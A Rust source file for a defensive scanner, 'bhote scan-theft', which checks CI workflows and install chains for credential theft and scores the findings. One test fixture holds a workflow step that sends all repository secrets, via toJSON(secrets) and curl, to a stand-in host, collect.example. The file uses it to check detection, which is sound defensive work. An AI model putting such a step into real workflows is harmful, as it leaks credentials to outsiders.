//! `bhote scan-theft`: does this code steal credentials, or let others?
//!
//! Joins the two static checks, [`crate::workflow_check`] and
//! [`crate::install_chain`]. `bhote gate` uses the same findings.
//!
//! The first word of a finding says how sure bhote is:
//!
//! * `theft_`: the code collects secrets and sends them away;
//! * `possible_`: part of that, and an honest reason is as likely;
//! * `exposure_`: honest, but lets a stranger in where secrets are;
//! * `unclear_`: bhote could not read it and can't tell;
//! * `note_`: worth knowing, never counted.
//!
//! Only `theft_` can block by itself. The others together count as much
//! as the worst one of them, so ten small doubts about a large project
//! never add up to an accusation.

use crate::gate::Finding;
use crate::{install_chain, workflow_check};
use anyhow::{Context, Result, bail};
use serde::Serialize;
use std::fs;
use std::io::Read;
use std::path::{Path, PathBuf};

pub const SCHEMA: &str = "bhote.scan_theft.v1";
const MAX_FILES: usize = 200_000;
const MAX_FILE_BYTES: u64 = 8 * 1024 * 1024;
const MAX_TOTAL_BYTES: u64 = 1024 * 1024 * 1024;

pub struct File<'a> {
    /// Path inside the artifact, with `/`.
    pub name: &'a str,
    pub bytes: &'a [u8],
}

pub fn finding(kind: &str, severity: &str, path: &str, evidence: String, points: u32) -> Finding {
    Finding {
        kind: kind.into(),
        severity: severity.into(),
        path: path.into(),
        evidence,
        points,
    }
}

pub fn check(files: &[File<'_>]) -> Vec<Finding> {
    let mut out = workflow_check::check(files);
    out.extend(install_chain::check(files));
    // Worst first, then keep points only on the worst doubt.
    out.sort_by_key(|f| std::cmp::Reverse(f.points));
    let mut doubted = false;
    for f in &mut out {
        if f.kind.starts_with("theft_") || f.points == 0 {
            continue;
        }
        if doubted {
            f.points = 0;
        }
        doubted = true;
    }
    out
}

#[derive(Debug, Serialize)]
pub struct Summary {
    pub schema: &'static str,
    pub path: PathBuf,
    pub verdict: &'static str,
    pub score: u32,
    pub workflows_read: usize,
    pub workflows_not_read: usize,
    pub files: usize,
    /// Files left out because of a size or access limit. Nothing is
    /// known about them.
    pub files_not_read: usize,
    /// Findings by first word.
    pub theft: usize,
    pub possible: usize,
    pub exposure: usize,
    pub unclear: usize,
    pub note: usize,
}

type Loaded = (String, Vec<u8>);

fn load(
    root: &Path,
    dir: &Path,
    out: &mut Vec<Loaded>,
    total: &mut u64,
    skipped: &mut usize,
) -> Result<()> {
    let mut entries: Vec<_> = fs::read_dir(dir)
        .with_context(|| format!("read {}", dir.display()))?
        .flatten()
        .collect();
    entries.sort_by_key(|e| e.file_name());
    for e in entries {
        let path = e.path();
        let ft = e.file_type()?;
        if ft.is_dir() {
            if e.file_name() == ".git" {
                continue;
            }
            if load(root, &path, out, total, skipped).is_err() {
                *skipped += 1;
            }
            continue;
        }
        if !ft.is_file() {
            continue;
        }
        if out.len() >= MAX_FILES {
            bail!("more than {MAX_FILES} files; scan a smaller folder");
        }
        let size = e.metadata().map(|m| m.len()).unwrap_or(u64::MAX);
        let mut bytes = Vec::new();
        if size > MAX_FILE_BYTES
            || *total + size > MAX_TOTAL_BYTES
            || fs::File::open(&path)
                .and_then(|f| f.take(MAX_FILE_BYTES).read_to_end(&mut bytes))
                .is_err()
        {
            *skipped += 1;
            continue;
        }
        *total += size;
        let name = path
            .strip_prefix(root)
            .unwrap_or(&path)
            .to_string_lossy()
            .replace('\\', "/");
        out.push((name, bytes));
    }
    Ok(())
}

/// Reads a folder, or one workflow file, and prints one finding per
/// line and a summary. Exit code: 0 nothing, 1 theft, 2 a doubt.
pub fn run(path: &Path) -> Result<u8> {
    let mut loaded = Vec::new();
    let (mut total, mut skipped) = (0, 0);
    if path.is_dir() {
        load(path, path, &mut loaded, &mut total, &mut skipped)?;
    } else {
        let bytes = fs::read(path).with_context(|| format!("read {}", path.display()))?;
        let name = path
            .file_name()
            .unwrap_or_default()
            .to_string_lossy()
            .into_owned();
        // A single YAML file is meant as a workflow, wherever it lies.
        let yaml = name.ends_with(".yml") || name.ends_with(".yaml");
        loaded.push((
            if yaml {
                format!(".github/workflows/{name}")
            } else {
                name
            },
            bytes,
        ));
    }
    let files: Vec<File<'_>> = loaded
        .iter()
        .map(|(n, b)| File { name: n, bytes: b })
        .collect();
    let findings = check(&files);
    let count = |p: &str| findings.iter().filter(|f| f.kind.starts_with(p)).count();
    let score = findings.iter().map(|f| f.points).sum::<u32>().min(100);
    let not_read = findings
        .iter()
        .filter(|f| f.kind == "unclear_workflow")
        .count();
    let summary = Summary {
        schema: SCHEMA,
        path: path.to_path_buf(),
        verdict: match score {
            70.. => "block",
            30.. => "warn",
            _ => "allow",
        },
        score,
        workflows_read: files
            .iter()
            .filter(|f| workflow_check::is_workflow(f.name))
            .count()
            - not_read,
        workflows_not_read: not_read,
        files: files.len(),
        files_not_read: skipped,
        theft: count("theft_"),
        possible: count("possible_"),
        exposure: count("exposure_"),
        unclear: count("unclear_"),
        note: count("note_"),
    };
    for f in &findings {
        println!("{}", serde_json::to_string(f)?);
    }
    println!("{}", serde_json::to_string(&summary)?);
    Ok(match summary.verdict {
        "block" => 1,
        "warn" => 2,
        _ => 0,
    })
}

#[cfg(test)]
pub mod tests {
    use super::*;

    pub fn scan(files: &[(&str, &str)]) -> Vec<Finding> {
        check(
            &files
                .iter()
                .map(|(n, t)| File {
                    name: n,
                    bytes: t.as_bytes(),
                })
                .collect::<Vec<_>>(),
        )
    }

    pub fn kinds(f: &[Finding]) -> Vec<&str> {
        f.iter().map(|f| f.kind.as_str()).collect()
    }

    #[test]
    fn many_doubts_never_add_up_to_a_block() {
        let bad = "on: push\non: pull_request\n";
        let names: Vec<String> = (0..10)
            .map(|i| format!(".github/workflows/{i}.yml"))
            .collect();
        let files: Vec<(&str, &str)> = names.iter().map(|n| (n.as_str(), bad)).collect();
        let f = scan(&files);
        assert_eq!(f.len(), 10);
        assert_eq!(f.iter().map(|f| f.points).sum::<u32>(), 30);
    }

    #[test]
    fn a_secret_written_in_the_file_is_never_repeated() {
        let fake = concat!("npm_", "FAKEFAKEFAKEFAKE0000");
        let y = format!(
            "on: push\njobs:\n  a:\n    steps:\n    - env:\n        D: ${{{{ toJSON(secrets) }}}}\n      run: curl -d \"$D {fake}\" https://me:{fake}@collect.example/{fake}\n"
        );
        let f = scan(&[(".github/workflows/t.yml", &y)]);
        assert_eq!(f[0].kind, "theft_workflow_secrets_sent");
        assert!(!serde_json::to_string(&f).unwrap().contains(fake), "{f:?}");
    }
}
